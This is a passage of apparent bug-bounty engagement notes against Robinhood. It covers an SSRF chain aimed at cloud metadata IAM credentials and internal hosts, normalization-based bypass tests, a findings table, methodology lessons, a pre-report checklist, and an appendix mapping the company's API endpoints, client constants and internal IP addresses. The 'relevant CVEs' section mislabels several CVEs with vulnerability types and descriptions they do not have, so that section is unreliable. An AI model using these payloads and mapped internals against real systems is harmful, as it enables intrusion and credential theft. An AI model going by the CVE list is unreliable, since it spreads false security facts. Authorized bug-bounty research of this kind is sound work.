        payload: http://169.254.169.254/latest/meta-data/

Step 3: If metadata accessible → get IAM credentials
        payload: http://169.254.169.254/latest/meta-data/iam/security-credentials/

Step 4: Target confirmed internal endpoints
        payload: https://api.dev.rhinternal.net/user/
        payload: https://api.dev.rhinternal.net/oauth2/token/

Step 5: Use apollo_namespace cookie to route to specific service
        Cookie: apollo_namespace=sheriff
        → Routes to https://api--sheriff.apollo.rhinternal.net
```

---

## 13. Normalization Attacks

### The Core Principle

Two components in the same system interpret the same input differently. The gap between their interpretations is the attack surface.

```
Input → Component A (interprets as X)
      → Component B (interprets as Y)
              ↓
         X ≠ Y = vulnerability
```

### Cookie Path Case Sensitivity

**The technique (from podcast):**

Browser cookie path matching is case-sensitive. HTTP servers are often case-insensitive for path routing.

```
Cookie set for:  /account/settings (exact path, lowercase)
Request to:      /account/Settings (capital S)

Browser: /account/Settings ≠ /account/settings → does NOT send cookie
Server:  /account/Settings = /account/settings → processes as same path
Result:  Security check that required the cookie is bypassed
```

**How to test on any target:**

```bash
# For each path-scoped security cookie, test with capital letters
# Normal request
GET /account/settings HTTP/1.1
Cookie: security_cookie=value

# Bypass attempt
GET /account/Settings HTTP/1.1
# Cookie NOT sent by browser (different path)
# Server processes as /account/settings anyway?
```

### Password Validation Normalization

From Chapter 6 of The Web Application Hacker's Handbook:

```
Test your own password with these mutations:
1. Remove last character:     P@ssw0rd! → P@ssw0rd
2. Change case of one char:   P@ssw0rd! → p@ssw0rd!
3. Remove special chars:      P@ssw0rd! → Passw0rd
4. Truncate to N chars:       P@ssw0rd! → P@ssw0r (N=7)

If any of these mutations succeeds:
→ Backend normalizes before comparing
→ Brute force space is dramatically reduced
→ Passwords like "password" match "Password123!"
```

### Other Normalization Targets

| Input Type | What to Test | Expected Gap |
|---|---|---|
| URL paths | Capital letters, trailing slash, double slash | WAF vs server case sensitivity |
| URL encoding | `%2f` vs `/`, `%20` vs `+` | WAF decodes differently than server |
| Unicode | `ﬁ` (ligature) vs `fi` (two chars) | Normalization before comparison |
| HTTP headers | `Content-Type` vs `content-type` | Proxy vs backend case sensitivity |
| Usernames | `Admin` vs `admin` vs `ADMIN` | Registration vs login case handling |
| Cookie names | `Session` vs `session` | Some parsers are case-sensitive |
| Null bytes | `admin%00user` | Truncation at null in some languages |

---

## 14. CVE and CWE Reference

### CWEs Encountered in This Engagement

| CWE | Name | Where Found | Outcome |
|---|---|---|---|
| CWE-200 | Information Exposure | `window.__RH__` token | Duplicate #3401843 |
| CWE-204 | Observable Response Discrepancy | Error message enumeration | Informative |
| CWE-307 | Improper Restriction of Login Attempts | — | Robinhood passes (lockout at 14) |
| CWE-330 | Use of Insufficiently Random Values | 90-day JWT observed | Untested |
| CWE-521 | Weak Password Requirements | Registration | Informative |
| CWE-598 | Information Exposure Through Query String | Reset URL with token | Low risk |
| CWE-639 | Authorization Bypass Through User-Controlled Key | /inbox/notifications/badge | Duplicate #3544794 |
| CWE-640 | Weak Password Recovery Mechanism | Reset token single-use? | Tested, passes |

### Relevant CVEs for Future Research

**JWT Algorithm Confusion:**
- CVE-2022-21449 (Java ECDSA "Psychic Signatures") — ES256 signature bypass
- CVE-2015-9235 (jsonwebtoken alg:none) — Classic alg:none
- These are patched but the technique pattern repeats in new libraries

**Host Header Injection:**
- CVE-2017-9506 (Atlassian) — password reset poisoning
- CVE-2016-6170 (BIND) — DNS rebinding via Host header
- Pattern: any application that constructs URLs using the Host header

**IDOR/Broken Object Level Authorization:**
- CVE-2018-9313 (Tinder) — IDOR on user profile data
- CVE-2019-11229 (GitLab) — IDOR on API endpoints
- Pattern: UUID or sequential ID in URL/parameter without authorization check

**OAuth Vulnerabilities:**
- CVE-2022-24823 (Netty) — OAuth token leakage in referrer
- CVE-2019-9766 (OAuth PKCE) — PKCE downgrade attack
- Pattern: state parameter missing, redirect_uri not validated, token in URL

**Session Management:**
- CVE-2011-2523 (vsftpd) — session fixation
- CVE-2022-0543 (Redis) — session data exposure
- Pattern: predictable tokens, tokens not invalidated on logout

**postMessage:**
- CVE-2018-6177 (Facebook) — postMessage origin bypass
- CVE-2020-6519 (multiple) — postMessage CORS bypass
- Pattern: async origin check, message data used without validation

**SSRF:**
- CVE-2019-0709 (Hyper-V) — SSRF to internal network
- CVE-2021-26855 (Exchange ProxyLogon) — SSRF to auth bypass
- Pattern: user-controlled URL parameter, server fetches it, internal services reachable

---

## 15. Methodology Lessons

### Lesson 1 — Map the Full Flow Before Testing

The password reset engagement wasted multiple sessions because the wrong endpoint was targeted. The endpoint that **constructs** the email link (`/password_reset/request/`) is different from the endpoint that **receives** the token (`/reset_password_form`). Always draw the complete flow before making any requests.

```
For every multi-step flow:
1. Complete it normally in browser with Burp logging all requests
2. Label each request with its purpose
3. Identify which request performs each security function
4. Test that specific request — not the one before or after it
```

### Lesson 2 — Chain Before Reporting

The three submissions that were closed (Informative or Duplicate) were all single-vulnerability reports. The IDOR on badge count was real but low-sensitivity. The window.__RH__ exposure was real but required XSS to exploit. The password policy was real but required brute force to exploit.

```
Before submitting, ask:
"What does an attacker do with this?"
If the answer requires another vulnerability:
→ Find that vulnerability first, then report the chain
If the answer is "nothing useful":
→ Don't submit, keep looking
If the answer is "take over an account" or "access sensitive data":
→ Submit with that impact demonstrated
```

### Lesson 3 — Target the Right Endpoint

When testing any injection or manipulation:
- Identify which endpoint processes the injection
- Identify which endpoint produces the output you want to influence
- These are often different endpoints

### Lesson 4 — Dead End Recognition

A surface is a dead end when:

1. The mitigation is at the infrastructure layer (CloudFront, Envoy) — application-level bypasses don't work
2. Multiple independent mitigations protect the same path — bypassing one doesn't help
3. The finding is a duplicate — same root cause reported previously

A surface is not a dead end when:
1. The account is incomplete and you can't reach the endpoint
2. You deliberately skipped it
3. You need another vulnerability to chain with it

### Lesson 5 — Read Response Headers Carefully

Every response header is data:

```
Server: envoy → identifies proxy layer
X-Envoy-Decorator-Operation: sheriff-server → identifies service name
Referrer-Policy: no-referrer → referrer leakage mitigated
Rh-Auth-Blocked-Reason: jwt_invalid → exact reason for auth failure
X-Cache: Error from cloudfront → blocked at CDN, not origin
window.releaseChannel: "canary" → routing to non-production channel
```

Changes in headers between normal and manipulated requests reveal what the injection affected.

### Lesson 6 — Use the OWASP WSTG Framework

Every test should map to a WSTG test case. This ensures:
- Coverage is systematic, not random
- Tests have accepted methodology to reference in reports
- You know what you've covered and what remains

```
WSTG-ATHN: Authentication testing
WSTG-SESS: Session management testing
WSTG-AUTHZ: Authorization testing (IDOR lives here)
WSTG-INPV: Input validation testing
WSTG-INFO: Information gathering
```

### Lesson 7 — Operational Security

Never share raw Burp captures without redacting:
- Passwords (replace with `<redacted>`)
- Active Bearer tokens (replace with `<token>`)
- Refresh tokens (replace with `<refresh_token>`)
- Personal email addresses if not test accounts
- Real API keys

Rotate credentials immediately after any exposure.

---

## 16. Pre-Report Gate Checklist

Run every finding through this checklist before submitting:

```
□ 1. Can an external attacker trigger this with no special access?
      No inbox access, no physical access, no prior knowledge required?

□ 2. What does the victim concretely lose?
      Account access / money / sensitive data / privacy?
      (Not: "an attacker could theoretically...")

□ 3. Have I searched HackerOne disclosures for this exact endpoint?
      Search: site:hackerone.com robinhood [endpoint_name]
      Search: site:hackerone.com robinhood [cwe_name]

□ 4. Can I add one more chain step to increase severity?
      Low + Low = Medium. Medium + chain = High.
      Don't report until you've exhausted the chain.

□ 5. Does my PoC work end-to-end right now?
      Not "should work" — actually works with current tokens?

□ 6. Is the impact section showing damage, not just the flaw?
      "I can read any user's portfolio data" not "IDOR exists"

□ 7. Have I run it through HackerOne's AI review first?
      Address any Category 7 (no demonstrated exploitation) flags
      before submitting.

□ 8. Is my severity rating conservative?
      Triage will upgrade a well-documented Medium.
      Triage will downgrade an overstated Critical immediately.
```

---

## Appendix — Key Infrastructure Details

### Authentication Constants

```
Client ID: c82SH0WZOsabOXGP2sxqcj34FxkvfnWRZBKlBjFS
API Version header: X-Robinhood-Api-Version: 1.431.4
reCAPTCHA key: 6Leq-w4qAAAAAEAT7gwYSJ21_sYIejmG73oR3fAO
```

### API Endpoints Mapped

```
POST   api.robinhood.com/oauth2/token/                    Login
POST   api.robinhood.com/oauth2/revoke_token/             Logout
POST   api.robinhood.com/challenge/create/forgot_password/ Reset initiation
POST   api.robinhood.com/password_reset/request/          Send reset email
POST   api.robinhood.com/password_reset/                  Complete reset
GET    api.robinhood.com/user/                            User profile
GET    api.robinhood.com/portfolios/                      Portfolio data
GET    api.robinhood.com/accounts/                        Account data
POST   api.robinhood.com/crumbs/lcm                       Analytics/telemetry
GET    robinhood.com/reset_password/                      Reset link handler
POST   robinhood.com/reset_password_form                  Token submission
```

### Internal Infrastructure

```
www.dev.rhinternal.net    → 18.173.227.228  (CloudFront, 403)
api.dev.rhinternal.net    → 18.154.55.132   (CloudFront, 403)
www.apollo.rhinternal.net → 10.4.131.25     (VPN-only, timeout)
                          → 10.4.85.231
                          → 10.4.113.30

Apollo URL pattern: https://api--{service}.apollo.rhinternal.net
Dev cookie domain: .dev.rhinternal.net (wildcard, all subdomains)
Service routing: apollo_namespace cookie
```

### Third-Party Integrations Identified

```
TrueLayer    → payment.truelayer.com / payment.truelayer-sandbox.com
Plaid        → cdn.plaid.com
Stripe       → api.stripe.com / js.stripe.com
Persona      → withpersona.com
Sentry       → o62437.ingest.sentry.io
Amplitude    → api2.amplitude.com
Google Analytics → www.google-analytics.com
Cloudflare ZT   → rh-zt-prod.cloudflareaccess.com
```

### JS Bundle Versions (May 2026 Snapshot)

```
App:      App-fd316458481043132e33.js
Vendor:   Vendor-04fa40052a3bf6694a80.js
Volatile: Volatile-3c477ec5a03f3bcfeb01.js
Runtime:  runtime-f05ead489107eea0a02d.js
Release:  2026.21.1493+d1a56035a774 (production)
          2026.21.4352+ee6b5e01278a (canary)
```

---

*Notes compiled from engagement session. Next review: complete Robinhood account or formal close and new program selection.*
